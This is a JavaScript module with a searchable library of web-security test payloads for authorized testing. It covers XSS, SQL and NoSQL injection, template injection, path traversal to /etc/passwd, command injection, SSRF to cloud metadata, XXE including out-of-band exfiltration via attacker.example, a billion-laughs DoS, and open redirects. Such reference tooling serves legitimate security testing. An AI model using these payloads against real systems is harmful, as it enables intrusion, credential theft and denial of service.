// Library of standard web-security TEST payloads for AUTHORIZED testing.
// Well-known detection/PoC strings (PayloadsAllTheThings-style), quick-copy in the UI.

const PAYLOADS = [
  // XSS — reflected/stored/DOM test strings
  { category: "XSS", label: "Classic script alert", payload: "<script>alert(1)</script>", note: "Basic reflected/stored test; a popup means raw HTML injection." },
  { category: "XSS", label: "Img onerror", payload: "\"><img src=x onerror=alert(1)>", note: "Breaks out of an attribute; fires on broken image load." },
  { category: "XSS", label: "SVG onload", payload: "<svg/onload=alert(1)>", note: "Inline SVG event handler; good where script tags are filtered." },
  { category: "XSS", label: "JavaScript URI", payload: "javascript:alert(1)", note: "Tests href/src sinks that accept javascript: scheme." },
  { category: "XSS", label: "Attribute breakout", payload: "\" autofocus onfocus=alert(1) x=\"", note: "Injects an event handler inside an existing tag attribute." },
  { category: "XSS", label: "Polyglot", payload: "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror=alert(1) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/onload=alert(1)//>", note: "Context-agnostic polyglot; fires across many parsing contexts." },
  { category: "XSS", label: "Body onload", payload: "<body onload=alert(1)>", note: "Event on a reconstructed body element." },
  { category: "XSS", label: "DOM hash sink", payload: "#<img src=x onerror=alert(1)>", note: "Tests client-side sinks reading location.hash/innerHTML." },

  // SQLi — detection + auth-bypass test strings
  { category: "SQLi", label: "Classic OR true", payload: "' OR '1'='1", note: "Auth-bypass probe; unexpected login or extra rows = injectable." },
  { category: "SQLi", label: "OR 1=1 comment", payload: "' OR 1=1-- -", note: "Comments out the rest of the query; true condition." },
  { category: "SQLi", label: "Admin comment bypass", payload: "admin'--", note: "Logs in as admin by truncating the password check." },
  { category: "SQLi", label: "UNION select", payload: "' UNION SELECT NULL,NULL,NULL-- -", note: "Column-count probe; no error = correct column number." },
  { category: "SQLi", label: "Time-based blind", payload: "' OR SLEEP(5)-- -", note: "A ~5s delay confirms blind MySQL injection." },
  { category: "SQLi", label: "Error-based", payload: "' AND extractvalue(1,concat(0x7e,version()))-- -", note: "Forces a MySQL error that leaks the version string." },
  { category: "SQLi", label: "Stacked query", payload: "'; WAITFOR DELAY '0:0:5'-- -", note: "MSSQL stacked time delay; ~5s pause = injectable." },
  { category: "SQLi", label: "Numeric OR", payload: "1 OR 1=1", note: "For unquoted numeric parameters." },

  // SSTI — template engine markers
  { category: "SSTI", label: "Math probe", payload: "{{7*7}}", note: "Renders 49 if a Jinja2/Twig template evaluates it." },
  { category: "SSTI", label: "Dollar brace", payload: "${7*7}", note: "Renders 49 in JSP EL / FreeMarker-style interpolation." },
  { category: "SSTI", label: "ERB tag", payload: "<%= 7*7 %>", note: "Renders 49 in Ruby ERB / EJS templates." },
  { category: "SSTI", label: "Hash brace", payload: "#{7*7}", note: "Renders 49 in Ruby/Thymeleaf-style expressions." },
  { category: "SSTI", label: "Twig/Jinja combo", payload: "{{7*'7'}}", note: "49 = Twig, 7777777 = Jinja2 — fingerprints the engine." },
  { category: "SSTI", label: "FreeMarker marker", payload: "<#assign x=7*7>${x}", note: "Renders 49 if Apache FreeMarker processes the input." },
  { category: "SSTI", label: "Velocity marker", payload: "#set($x=7*7)$x", note: "Renders 49 in Apache Velocity templates." },

  // LFI / Path Traversal
  { category: "LFI / Path Traversal", label: "Unix passwd", payload: "../../../../etc/passwd", note: "Reads /etc/passwd; root:x:0:0 confirms traversal." },
  { category: "LFI / Path Traversal", label: "Doubled slash bypass", payload: "....//....//....//etc/passwd", note: "Defeats naive single-pass ../ stripping." },
  { category: "LFI / Path Traversal", label: "PHP filter wrapper", payload: "php://filter/convert.base64-encode/resource=index.php", note: "Returns the source as base64 instead of executing it." },
  { category: "LFI / Path Traversal", label: "Null-byte terminator", payload: "../../../../etc/passwd%00", note: "Legacy PHP trick to truncate an appended extension." },
  { category: "LFI / Path Traversal", label: "Windows win.ini", payload: "..\\..\\..\\..\\windows\\win.ini", note: "Windows traversal; [fonts] section confirms a read." },
  { category: "LFI / Path Traversal", label: "URL-encoded traversal", payload: "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", note: "Encoded ../ to bypass filters that match literals." },
  { category: "LFI / Path Traversal", label: "Absolute path", payload: "/etc/passwd", note: "Tests sinks that accept an absolute path directly." },

  // Command Injection
  { category: "Command Injection", label: "Semicolon id", payload: "; id", note: "Chains a command; uid=/gid= output confirms execution." },
  { category: "Command Injection", label: "Pipe id", payload: "| id", note: "Pipes output into id; works where ; is filtered." },
  { category: "Command Injection", label: "Subshell id", payload: "$(id)", note: "Command substitution; executes inside the host command." },
  { category: "Command Injection", label: "Backtick id", payload: "`id`", note: "Legacy backtick substitution." },
  { category: "Command Injection", label: "AND whoami", payload: "&& whoami", note: "Runs only if the first command succeeds; returns the user." },
  { category: "Command Injection", label: "Newline injection", payload: "%0a id", note: "Encoded newline starts a fresh command line." },
  { category: "Command Injection", label: "Time-delay probe", payload: "; sleep 5", note: "~5s delay confirms blind command injection." },

  // SSRF
  { category: "SSRF", label: "AWS metadata", payload: "http://169.254.169.254/latest/meta-data/", note: "Cloud metadata endpoint; a listing can leak IAM creds." },
  { category: "SSRF", label: "Localhost port", payload: "http://localhost:80", note: "Probes internal services bound to loopback." },
  { category: "SSRF", label: "File scheme", payload: "file:///etc/passwd", note: "Reads local files if the fetcher honors file://." },
  { category: "SSRF", label: "Gopher scheme", payload: "gopher://127.0.0.1:6379/_PING%0D%0A", note: "Crafts raw TCP to internal services (e.g. Redis)." },
  { category: "SSRF", label: "GCP metadata", payload: "http://metadata.google.internal/computeMetadata/v1/", note: "GCP metadata service; needs Metadata-Flavor header." },
  { category: "SSRF", label: "Decimal IP bypass", payload: "http://2130706433/", note: "Decimal form of 127.0.0.1 to dodge string filters." },
  { category: "SSRF", label: "DNS rebinding note", payload: "http://attacker-controlled-rebind.example/", note: "Host resolves public then internal to bypass allow-lists." },

  // XXE
  { category: "XXE", label: "Classic file read", payload: "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>", note: "External entity echoes /etc/passwd into the response." },
  { category: "XXE", label: "SSRF via entity", payload: "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://169.254.169.254/\">]><foo>&xxe;</foo>", note: "Uses the XML parser to reach internal URLs." },
  { category: "XXE", label: "PHP base64 wrapper", payload: "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"php://filter/convert.base64-encode/resource=/etc/passwd\">]><foo>&xxe;</foo>", note: "Base64-wraps the file so binary/XML-breaking bytes survive." },
  { category: "XXE", label: "Parameter entity OOB", payload: "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"http://attacker.example/evil.dtd\"> %xxe;]>", note: "Blind/out-of-band exfiltration via an external DTD." },
  { category: "XXE", label: "Billion laughs", payload: "<?xml version=\"1.0\"?><!DOCTYPE lolz [<!ENTITY lol \"lol\"><!ENTITY lol2 \"&lol;&lol;&lol;&lol;&lol;\">]><lolz>&lol2;</lolz>", note: "Entity-expansion DoS probe; use with care on authorized targets." },

  // Open Redirect
  { category: "Open Redirect", label: "Protocol-relative", payload: "//evil.com", note: "Browser treats it as an absolute URL to another host." },
  { category: "Open Redirect", label: "Backslash trick", payload: "/\\evil.com", note: "Some parsers normalize \\ to / and redirect off-site." },
  { category: "Open Redirect", label: "Scheme without slashes", payload: "https:evil.com", note: "Missing // still resolves to the external host in some clients." },
  { category: "Open Redirect", label: "At-sign confusion", payload: "https://trusted.example@evil.com", note: "Everything before @ is userinfo; host is evil.com." },
  { category: "Open Redirect", label: "Whitelist suffix bypass", payload: "https://evil.com/trusted.example", note: "Tests naive 'contains trusted domain' checks." },
  { category: "Open Redirect", label: "Encoded slashes", payload: "/%2f%2fevil.com", note: "URL-encoded // to slip past literal filters." },

  // NoSQL Injection
  { category: "NoSQL Injection", label: "Not-equal operator", payload: "{\"$ne\":null}", note: "Matches any non-null value; bypasses equality auth checks." },
  { category: "NoSQL Injection", label: "Greater-than empty", payload: "{\"$gt\":\"\"}", note: "Matches any string; returns the first/any record." },
  { category: "NoSQL Injection", label: "JS OR bypass", payload: "admin'||'1'=='1", note: "Breaks out of a $where/eval string comparison." },
  { category: "NoSQL Injection", label: "Regex match-all", payload: "{\"$regex\":\".*\"}", note: "Matches everything; useful for blind field extraction." },
  { category: "NoSQL Injection", label: "Always-true where", payload: "{\"$where\":\"1==1\"}", note: "Server-side JS condition that is always true." },
  { category: "NoSQL Injection", label: "Operator in query param", payload: "username[$ne]=&password[$ne]=", note: "Array/bracket syntax turns form params into operators." },
];

// Distinct category names in a sensible, grouped order.
function categories() {
  const order = [
    "XSS",
    "SQLi",
    "SSTI",
    "LFI / Path Traversal",
    "Command Injection",
    "SSRF",
    "XXE",
    "Open Redirect",
    "NoSQL Injection",
  ];
  // Keep only categories that actually appear in PAYLOADS, preserving order.
  const present = order.filter((name) => PAYLOADS.some((item) => item?.category === name));
  // Append any categories not covered by the preset order.
  const extras = PAYLOADS.map((item) => item?.category).filter((name) => !order.includes(name));
  const uniqueExtras = extras.filter((name, index) => extras.indexOf(name) === index);
  return present.concat(uniqueExtras);
}

// Entries for a category, matched case-insensitively; unknown → [].
function byCategory(category) {
  if (typeof category !== "string") {
    return [];
  }
  const needle = category.trim().toLowerCase();
  return PAYLOADS.filter((item) => item?.category?.toLowerCase() === needle);
}

// Entries whose label/payload/category/note contains the query; empty → all; non-string → [].
function search(query) {
  if (typeof query !== "string") {
    return [];
  }
  const needle = query.trim().toLowerCase();
  if (needle === "") {
    return PAYLOADS.slice();
  }
  return PAYLOADS.filter((item) => {
    const haystack = [item?.category, item?.label, item?.payload, item?.note]
      .map((field) => (field ?? "").toLowerCase())
      .join(" ");
    return haystack.includes(needle);
  });
}

module.exports = { PAYLOADS, categories, byCategory, search };
